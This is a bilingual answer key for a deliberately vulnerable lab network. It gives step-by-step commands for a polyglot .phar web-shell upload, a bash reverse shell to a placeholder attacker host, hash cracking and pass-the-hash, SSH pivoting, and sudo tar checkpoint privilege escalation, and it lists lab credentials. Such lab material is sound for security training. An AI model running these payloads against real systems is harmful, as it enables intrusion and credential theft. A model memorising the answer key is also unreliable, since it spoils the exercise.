# BLACK ARCHIVE — Payload Reference / Payload 速查

> Internal reference for the hardened attack chain (branch `claude/project-thread-a5jq70`, commit `76ca7ac`).
> All values below were read from the actual lab files and verified against running containers. Do not substitute older values.
>
> 本文件是補強後攻擊鏈的 payload 速查（工作分支 `claude/project-thread-a5jq70`，commit `76ca7ac`）。
> 以下所有值都從實際靶機檔案讀出，並對 running containers 驗證過，請勿沿用舊值。

Each section gives the English note first, then the Traditional-Chinese note. Commands and payloads are language-neutral and shared by both.

每節先英文、後繁體中文；指令與 payload 兩套語言共用。

---

## 0. Targets / 目標

| Host | Role | English stack | ZH stack (`lab/docker-compose.zh.yml`) |
|---|---|---|---|
| FRONTIER | public portal + webmail | `http://localhost:8080`, webmail `:8025` | `http://localhost:18080`, webmail `:18025` |
| RELAY | DMZ gateway + MariaDB + SMB sync | `172.20.1.12` / internal `10.10.0.12`, no host port | `172.21.*` / `10.11.*` |
| ARCHIVE | `cairn.internal` records + SMB | internal `10.10.0.15`, no host port | internal, no host port |

RELAY and ARCHIVE have no published host port — reach them only by pivoting through the shell on FRONTIER.

RELAY 與 ARCHIVE 沒有對外 host port，只能透過 FRONTIER 上的 shell 轉進去。

---

## 1. Initial foothold — upload a `.phar` web shell / 初始立足點——上傳 `.phar` web shell

**EN.** The intake page lives at `?page=upload` but is no longer linked from the nav. Ticket SUP-3306 says it still opens under its old name, Upload, the same way as every other page. Content discovery finds it too:

**ZH.** 上傳頁在 `?page=upload`，但已從導覽列拿掉。工單 SUP-3306 說它改名前叫「上傳」，網址沒改，開法跟其他頁一樣。掃描也找得到：

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u 'http://localhost:8080/?page=FUZZ' -mode clusterbomb -fs 0
# finds: upload
```

**EN.** The handler uses an **extension denylist**, not an allowlist, and still runs `getimagesize()`. The denylist is:
`php php3 php4 php5 php7 php8 phps pht phtml shtml cgi pl py sh htaccess`. It does **not** contain `phar`, and nginx is configured to execute `\.(php|phtml|phar)$` (php-fpm `security.limit_extensions = .php .phtml .phar`). So the only working payload is a **GIF/PHP polyglot with a `.phar` extension**: the `GIF89a` magic bytes satisfy `getimagesize()`, the `.phar` extension dodges the denylist, and nginx still hands it to php-fpm.

**ZH.** 上傳處理用的是**副檔名黑名單**（不是白名單），而且 `getimagesize()` 還在。黑名單是：
`php php3 php4 php5 php7 php8 phps pht phtml shtml cgi pl py sh htaccess`。裡面**沒有** `phar`，而 nginx 設定會執行 `\.(php|phtml|phar)$`（php-fpm `security.limit_extensions = .php .phtml .phar`）。所以唯一能用的 payload 是**副檔名為 `.phar` 的 GIF/PHP 多型檔**：`GIF89a` magic bytes 騙過 `getimagesize()`，`.phar` 繞過黑名單，nginx 仍會交給 php-fpm 執行。

```bash
# Build the polyglot: real GIF header + PHP payload, saved as .phar
printf 'GIF89a;\n<?php system($_GET["c"]); ?>\n' > shell.phar

# Upload it
curl -s -F 'file=@shell.phar' 'http://localhost:8080/?page=upload'

# Execute — the file is served from /uploads/ and run through the phar handler
curl -s 'http://localhost:8080/uploads/shell.phar?c=id'
# uid=33(www-data) gid=33(www-data) groups=33(www-data)

# What the index cards on the case pages point to
curl -s 'http://localhost:8080/uploads/shell.phar?c=cat+/var/backups/roster/intake/*'
```

**EN.** Things that do **not** work (verified): any `.php*`/`.phtml`/`.pht` name is rejected with "file type not permitted"; a bare `.phar` with no image header is rejected by `getimagesize()`; `.phtm`, `.inc` and `.php.jpg` are rejected the same way. `/uploads/` and `/notes/` both return **403** (directory listing is off), so you cannot browse them — you must know or guess the filename.

**ZH.** 以下做法**無效**（已驗證）：任何 `.php*`／`.phtml`／`.pht` 檔名都會被「file type not permitted」擋掉；沒有 image header 的純 `.phar` 會被 `getimagesize()` 擋掉；`.phtm`、`.inc`、`.php.jpg` 同樣會被擋掉。`/uploads/` 與 `/notes/` 都回 **403**（關閉目錄列出），無法用瀏覽目錄的方式找檔案，必須知道或猜出檔名。

---

## 2. Upgrade to an interactive shell / 升級成互動式 shell

```bash
# Attacker listener
nc -lvnp 4444

# Trigger a reverse shell through the webshell (URL-encode the command)
curl -s 'http://localhost:8080/uploads/shell.phar' \
  --data-urlencode 'c=bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"' -G

# On the listener, stabilise the TTY
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl-Z ; stty raw -echo ; fg ; export TERM=xterm
```

---

## 3. Crack the webmail MD5 → webmail login / 破解 webmail MD5 → 登入 webmail

**EN.** From the `www-data` shell, read the webmail source. Credentials are stored as **unsalted MD5** in `/opt/webmail/webmail.py` (`USERS = { "sysadmin": "5c7da212ccd2405e03e3857b5223e504", ... }`, compared with `hashlib.md5(pw.encode()).hexdigest()`). The password is in no wordlist. Its shape comes from the public site: `accounts.txt` (linked under Support Tickets) gives the template as building, extension and eight random digits, and says `sysadmin` is the Helpdesk's shared login; the directory puts the Helpdesk in Building 2 on extension 4301. Crack it offline with that mask. The mail itself (`content.py`) is readable only by the `webmail` account.

**ZH.** 在 `www-data` shell 裡讀 webmail 原始碼。帳密在 `/opt/webmail/webmail.py` 裡存成**無鹽 MD5**（`USERS = { "sysadmin": "5c7da212ccd2405e03e3857b5223e504", ... }`，用 `hashlib.md5(pw.encode()).hexdigest()` 比對）。密碼不在任何字典檔裡，要先從公開網站推出格式：`accounts.txt`（支援工單頁的共用筆記有連結）寫明範本是「大樓-分機-八個隨機數字」，舉 Records 的 `B4-4120-` 為例，並說 `sysadmin` 是服務台的共用帳號、還在用當初那張卡。通訊錄上服務台在 Building 2，分機 4301，所以密碼是 `B2-4301-` 加八個數字。工單 SUP-3266 與 `todo.txt` 是同一件事的旁證。再用這個 mask 離線破解。信件內容（`content.py`）只有 `webmail` 帳號讀得到。

```bash
cat /opt/webmail/webmail.py | grep -A3 USERS
echo '5c7da212ccd2405e03e3857b5223e504' > webmail.hash
hashcat -m 0 -a 3 webmail.hash 'B2-4301-?d?d?d?d?d?d?d?d'
# 5c7da212ccd2405e03e3857b5223e504:B2-4301-70122611
```

Log in to webmail as `sysadmin` / `B2-4301-70122611`. (The `devuser` digest `09c22362404c714872bd726ab42a6bef` is a dead lead.)

以 `sysadmin` / `B2-4301-70122611` 登入 webmail。（`devuser` 的 digest `09c22362404c714872bd726ab42a6bef` 是死線索。）

---

## 4. Pivot to RELAY over SSH / 透過 SSH 轉進 RELAY

**EN.** Inside the webmail inbox, the mail subject *"LEDGER Terminal Access (old creds, deprecated?)"* notes that since change **SYS-4419** the gateway SSH realm was split off from ROSTER and the `sysadmin` password was reset to a temporary one: **`Ldgr-Duty#4471`**. This is the real RELAY SSH credential — the old `admin123` does not work anymore (per-host passwords now).

**ZH.** webmail 收件匣裡那封主旨為 *「LEDGER Terminal Access (old creds, deprecated?)」* 的信指出：自變更 **SYS-4419** 起，gateway 的 SSH 認證跟 ROSTER 拆開，`sysadmin` 密碼被重設成暫時密碼 **`Ldgr-Duty#4471`**。這才是 RELAY 真正的 SSH 憑證——舊的 `admin123` 已失效（現在每台主機各自一組密碼）。

```bash
# From the FRONTIER shell. FRONTIER only sits on the DMZ, so use the DMZ address
# (10.10.0.12 is the internal side and is not reachable from here):
ssh sysadmin@172.20.1.12     # password: Ldgr-Duty#4471
```

**EN.** Set up a reverse dynamic SOCKS proxy so attacker tools can reach the internal net:

**ZH.** 架一個 reverse dynamic SOCKS，讓攻擊端工具能打內網：

```bash
# on RELAY, back to the attacker:
ssh -R 1080 attacker@ATTACKER_IP
# attacker /etc/proxychains4.conf: socks5 127.0.0.1 1080
```

---

## 5. RELAY MariaDB → SMB NT hash + backup account / RELAY MariaDB → SMB NT hash 與 backup 帳號

**EN.** RELAY runs MariaDB (`root` / `S3cretDB!2024`). The `service_accounts` table now stores the CAIRN Fileshare password as an **NT hash**, not plaintext, and the backup account password was changed:

**ZH.** RELAY 跑 MariaDB（`root` / `S3cretDB!2024`）。`service_accounts` 表現在把 CAIRN Fileshare 密碼存成 **NT hash**（非明文），backup 帳號密碼也改了：

```bash
# On RELAY. ~/duty_log.txt says where the index is and that this login opens it
mariadb -u root -p'S3cretDB!2024' ledger
```

```sql
SELECT service_name, username, password, host, notes FROM service_accounts;
-- CAIRN Fileshare | sysadmin | 094a00b344f30bd97254e4626887f893 | cairn.internal | ... NT hash ...
-- Gateway Maintenance SSH | backup | bkp_9Vq2-Lr7Tz | relay.internal | Used for automated backups
```

So `backup` / `bkp_9Vq2-Lr7Tz` (no longer `backup/backup`), and the CAIRN SMB secret is the NT hash `094a00b344f30bd97254e4626887f893`.

所以 `backup` / `bkp_9Vq2-Lr7Tz`（不再是 `backup/backup`），CAIRN SMB 的憑證是 NT hash `094a00b344f30bd97254e4626887f893`。

### 5a. Crack the NT hash *or* pass-the-hash / 破解 NT hash 或直接 pass-the-hash

```bash
# Option A: crack offline
echo '094a00b344f30bd97254e4626887f893' > smb.hash
hashcat -m 1000 -a 0 smb.hash /usr/share/wordlists/rockyou.txt
# 094a00b344f30bd97254e4626887f893:microfilm

# Option B: pass-the-hash, no cracking needed (see §6)
```

---

## 6. ARCHIVE SMB / ARCHIVE SMB

**EN.** The ARCHIVE SMB share (`cairn.internal`, `sysadmin`) accepts the cracked password **`microfilm`**, or the NT hash directly via pass-the-hash. The server accepts everything from SMB1 up to SMB3, so a default `smbclient` connects as is.

**ZH.** ARCHIVE 的 SMB 分享（`cairn.internal`、`sysadmin`）吃破解出來的密碼 **`microfilm`**，或直接用 NT hash 做 pass-the-hash。該 server 從 SMB1 到 SMB3 都收，`smbclient` 用預設參數就能連。

```bash
# With the cracked password
proxychains4 smbclient //cairn.internal/confidential -U sysadmin%microfilm

# Pass-the-hash (no plaintext)
proxychains4 smbclient //cairn.internal/confidential \
    -U 'sysadmin%094a00b344f30bd97254e4626887f893' --pw-nt-hash
```

**EN.** Do not add `-m NT1`: current `smbclient` versions refuse it with `NT_STATUS_INVALID_PARAMETER_MIX`. To force SMB1 on purpose, set both ends of the range:

**ZH.** 不要加 `-m NT1`，新版 `smbclient` 會噴 `NT_STATUS_INVALID_PARAMETER_MIX`。真的要強制走 SMB1，就把範圍兩端都設好：

```bash
smbclient //cairn.internal/confidential -U sysadmin%microfilm \
    --option='client min protocol=NT1' --option='client max protocol=NT1'
```

The `confidential` share holds `cairn_backup_key` (the ARCHIVE SSH private key, passphrase-protected) among the records. `legacy_service_credentials.txt` says the passphrase is filed with the 07-B custody record: record 106 on the records terminal, which is sealed. Release it with the subject's originating case number (worked out from the training roster and records 104/105):

`confidential` 分享裡放著 `cairn_backup_key`（ARCHIVE 的 SSH 私鑰，有通行碼）以及其他紀錄。`legacy_service_credentials.txt` 說通行碼登記在 07-B 的保管紀錄，也就是終端機上封存的 106。用對象的原始案件編號調閱（從訓練名冊與 104、105 推出）：

```bash
proxychains4 curl -b cairn_cookies.txt -X POST http://cairn.internal:8080/records/106 \
    --data-urlencode 'case_number=OCPA-R4-11887'
proxychains4 curl -b cairn_cookies.txt http://cairn.internal:8080/records/106
```

---

## 7. SSH to ARCHIVE with the key / 用私鑰 SSH 進 ARCHIVE

**EN.** ARCHIVE has `PasswordAuthentication no`, so `microfilm` is useless for SSH — only the key from the SMB share works, with the passphrase from record 106:

**ZH.** ARCHIVE 設了 `PasswordAuthentication no`，所以 `microfilm` 對 SSH 無效，只有 SMB 分享裡那把私鑰能用，通行碼來自 106：

```bash
chmod 600 cairn_backup_key
proxychains4 ssh -i cairn_backup_key sysadmin@cairn.internal   # VLT-7730-quarry-ember-52
```

---

## 8. Root on ARCHIVE — sudo `tar` wildcard injection / ARCHIVE root——sudo `tar` 萬用字元注入

**EN.** `sudo -l` shows one NOPASSWD rule (`/etc/sudoers.d/cairn-export`):

**ZH.** `sudo -l` 顯示一條 NOPASSWD 規則（`/etc/sudoers.d/cairn-export`）：

```
sysadmin ALL=(root) NOPASSWD: /usr/bin/tar -czf /var/backups/cairn/records-*.tgz /srv/share/*
```

**EN.** The rule looks narrow, but a sudoers `*` matches anything **including spaces**. So you can append extra `tar` options after the source argument. GTFOBins' `tar --checkpoint` runs an arbitrary command at a checkpoint:

**ZH.** 規則看起來很窄，但 sudoers 的 `*` **連空白都匹配**，所以可以在來源參數後面接額外的 `tar` 選項。GTFOBins 的 `tar --checkpoint` 會在 checkpoint 時執行任意指令：

```bash
cat > /tmp/x.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash
EOF
chmod +x /tmp/x.sh

sudo /usr/bin/tar -czf /var/backups/cairn/records-x.tgz /srv/share/public \
     --checkpoint=1 --checkpoint-action=exec=/tmp/x.sh

/tmp/rootbash -p
# id → uid=0(root)
# read /root/cairn_disposition_review.txt
```

---

## Credential summary / 憑證總表

| Where used | Credential | Source | Notes |
|---|---|---|---|
| webmail `sysadmin` | `B2-4301-70122611` | crack MD5 `5c7da212ccd2405e03e3857b5223e504` in `/opt/webmail/webmail.py` | unsalted, `hashcat -m 0 -a 3` with the login-card mask |
| RELAY SSH `sysadmin` | `Ldgr-Duty#4471` | webmail mail "LEDGER Terminal Access" / SYS-4419 | `admin123` is dead |
| RELAY SSH `backup` | `bkp_9Vq2-Lr7Tz` | MariaDB `service_accounts` | was `backup/backup` |
| RELAY MariaDB `root` | `S3cretDB!2024` | webmail "Sandbox DB migration" mail | unchanged |
| ARCHIVE SMB `sysadmin` | `microfilm` (NT `094a00b…`) | MariaDB `service_accounts` NT hash | `hashcat -m 1000` or PtH |
| ARCHIVE SSH | key `cairn_backup_key`, passphrase `VLT-7730-quarry-ember-52` | SMB `confidential` share; sealed record 106 | password auth is off |
| CAIRN Records Terminal `administrator` | `Records!Access99` | process list on RELAY while the share check runs (`ps -eo user:12,args`, a round every three minutes); `/etc/ledger/sync.conf` is no longer readable | unchanged |

**Red herrings (do not work) / 紅鯡魚（無效）:** `admin123`, `backup/backup`, `svc-relay/R3lay!Access9`, and everything in `legacy_service_credentials.txt` (`devuser2024`, `deploy!`, …). The `notes/accounts.txt` + `welcome.txt` default-password derivation now yields a value that fails SSH.
